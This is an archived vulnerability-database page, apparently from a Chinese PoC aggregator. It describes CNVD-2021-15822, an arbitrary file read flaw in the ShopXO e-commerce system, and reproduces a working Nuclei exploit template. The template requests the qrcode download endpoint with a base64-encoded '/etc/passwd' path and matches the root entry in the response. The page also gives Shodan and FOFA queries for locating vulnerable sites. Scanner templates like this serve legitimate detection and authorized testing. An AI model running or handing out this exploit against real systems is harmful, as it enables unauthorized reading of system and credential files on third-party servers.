---
title: 'CNVD-2021-15822: ShopXO Download File Read'
cve: ''
severity: 高危
type: ''
vendor: shopxo
product: ShopXO
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cnvd/2021/CNVD-2021-15822.yaml
biupoc_url: https://poc.biu.life/ti/6XNNMWW8H-iRRM7VPLTciBebxz-baVTyq2veR1a8i9Wm-O6cAzqKohXeTdXwORyFniM7K6ThYLlSFUUSANhLzRVX
references:
- https://www.cnvd.org.cn/flaw/show/CNVD-2021-15822
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/cms/ShopXO-download-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E-CNVD-2021-15822.md
- https://blog.csdn.net/qq_48985780/article/details/122218091
- https://github.com/Threekiii/Awesome-POC/blob/master/Web%E5%BA%94%E7%94%A8%E6%BC%8F%E6%B4%9E/ShopXO%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E%20CNVD-2021-15822.md
- https://s4e.io/tools/shopxo-arbitrary-file-read-cnvd-2021-15822
- https://github.com/MY0723/goby-poc/blob/goby-poc/ShopXO_download_File_read_CNVD_2021_15822.go
- https://github.com/D-Haiming/gobypoc/blob/main/ShopXO_download_Arbitrary_file_read_CNVD_2021_15822.json
- https://github.com/ping-0day/templates/blob/main/CNVD-2021-15822.yaml
---

# CNVD-2021-15822: ShopXO Download File Read

> 数据来源：[BiuPoC](https://poc.biu.life/ti/6XNNMWW8H-iRRM7VPLTciBebxz-baVTyq2veR1a8i9Wm-O6cAzqKohXeTdXwORyFniM7K6ThYLlSFUUSANhLzRVX) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：ShopXO
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

ShopXO is an open source enterprise-level open source e-commerce system. ShopXO has an arbitrary file reading vulnerability, which can be used by attackers to obtain sensitive information.

## PoC

```yaml
id: CNVD-2021-15822

info:
  name: ShopXO Download File Read
  author: pikpikcu
  severity: high
  description: |
    ShopXO is an open source enterprise-level open source e-commerce system. ShopXO has an arbitrary file reading vulnerability, which can be used by attackers to obtain sensitive information.
  reference:
    - https://mp.weixin.qq.com/s/69cDWCDoVXRhehqaHPgYog
  classification:
    cpe: cpe:2.3:a:shopxo:shopxo:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 1
    vendor: shopxo
    product: shopxo
    shodan-query: title:"ShopXO企业级B2C电商系统提供商"
    fofa-query: app="ShopXO企业级B2C电商系统提供商"
  tags: cnvd2021,cnvd,shopxo,lfi,vuln

http:
  - raw:
      - |
        GET /public/index.php?s=/index/qrcode/download/url/L2V0Yy9wYXNzd2Q=  HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

    matchers-condition: and
    matchers:
      - type: regex
        regex:
          - "root:.*:0:0:"

      - type: status
        status:
          - 200
# digest: 490a00463044022018b7f1ec4526ea15e0837ef6030b3c71e6abae22986a5cc452c06952b0f8b45f02201d3693a05c9ed4bbe7cc5b143ed860c0bec0a95808eff942ee68f4b3b5f3d0b0:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_cnvd-2021-15822-shopxo-download-file-read.yaml`](../../pocs/2025/2025_cnvd-2021-15822-shopxo-download-file-read.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cnvd/2021/CNVD-2021-15822.yaml
- https://www.cnvd.org.cn/flaw/show/CNVD-2021-15822
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/cms/ShopXO-download-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E-CNVD-2021-15822.md
- https://blog.csdn.net/qq_48985780/article/details/122218091
- https://github.com/Threekiii/Awesome-POC/blob/master/Web%E5%BA%94%E7%94%A8%E6%BC%8F%E6%B4%9E/ShopXO%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E%20CNVD-2021-15822.md
- https://s4e.io/tools/shopxo-arbitrary-file-read-cnvd-2021-15822
- https://github.com/MY0723/goby-poc/blob/goby-poc/ShopXO_download_File_read_CNVD_2021_15822.go
- https://github.com/D-Haiming/gobypoc/blob/main/ShopXO_download_Arbitrary_file_read_CNVD_2021_15822.json
- https://github.com/ping-0day/templates/blob/main/CNVD-2021-15822.yaml
